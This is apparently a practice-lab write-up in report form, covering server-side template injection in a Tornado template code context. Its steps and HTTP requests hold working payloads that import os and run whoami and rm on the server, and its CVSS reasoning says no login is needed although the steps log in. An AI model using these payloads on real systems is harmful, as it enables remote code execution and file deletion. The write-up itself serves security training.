# <span style="color:#1a365d;">Title: Server-Side Template Injection in Code Context Allowing Remote Code Execution</span>

## <span style="color:#2b6cb0;">Description</span>
The application is vulnerable to Server-Side Template Injection (SSTI) in the preferred display name functionality. The input is evaluated inside a Tornado template code context (Python). An attacker can inject template directives that break out of the string context and execute Python OS commands.

The application evaluates the preferred name inside an expression, e.g. Hello {{user.nickname}}.

By injecting Python code and template escape brackets, the attacker can execute arbitrary functions.

## <span style="color:#2b6cb0;">Steps to Exploit</span>
1. Log in with the credentials wiener:peter.
2. Go to the 'My Account' page.
3. Change the preferred display name format and intercept the request in Burp Suite.
4. Locate the blog-post-author-display parameter.
5. Set the parameter value to: user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
6. URL-encode the payload and forward the request.
7. Verify that the file morale.txt is deleted.

## <span style="color:#2b6cb0;">Proof of Concept</span>
It is possible to update the email and set a preferred name:





![img](images/Lab_08_SSTI_Code_Context/2.png)
![img](images/Lab_08_SSTI_Code_Context/3.png)


If you change it to the nickname, in the comments you see H0td0g:



![img](images/Lab_08_SSTI_Code_Context/4.png)


```
POST /my-account/change-blog-post-author-display HTTP/2
...

blog-post-author-display=user.nickname}}{{2*2}}&csrf=PdLe58H5wvdQEv1PtPmQOJMvRz3krZgs
```





![img](images/Lab_08_SSTI_Code_Context/5.png)
![img](images/Lab_08_SSTI_Code_Context/6.png)


```
POST /my-account/change-blog-post-author-display HTTP/2
...

blog-post-author-display=user.nickname}}{%+import+os+%}{{os.popen("whoami").read()}}&csrf=PdLe58H5wvdQEv1PtPmQOJMvRz3krZgs
```





![img](images/Lab_08_SSTI_Code_Context/7.png)
![img](images/Lab_08_SSTI_Code_Context/8.png)


``` 
POST /my-account/change-blog-post-author-display HTTP/2
...

blog-post-author-display=user.nickname}}{%+import+os+%}{{os.popen("rm+/home/carlos/morale.txt").read()}}&csrf=PdLe58H5wvdQEv1PtPmQOJMvRz3krZgs
```



![img](images/Lab_08_SSTI_Code_Context/9.png)


## <span style="color:#2b6cb0;">Impact</span>
• Remote Code Execution (RCE) on the server.
• Access to filesystem and python process execution.

## <span style="color:#2b6cb0;">Mitigation / Remediation</span>
1. Prevent users from customizing template interpolation syntax or templates.
2. Restrict template evaluation permissions to read-only attributes.
3. Disable import functions inside the template engine context.


## <span style="color:#2b6cb0;">CVSS Score</span>
CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

## <span style="color:#2b6cb0;">CVSS Justification</span>
Attack Vector: Network (Exploitable remotely through a web request)
Attack Complexity: Low (No special conditions required)
Privileges Required: None (Attacker does not need Authentication)
User Interaction: None (No user action required)
Scope: Unchanged (Impact remains within the application)
Confidentiality Impact: High (Access to server directories and files)
Integrity Impact: High (Ability to run shell commands to modify data)
Availability Impact: High (Ability to execute system shutdown commands)
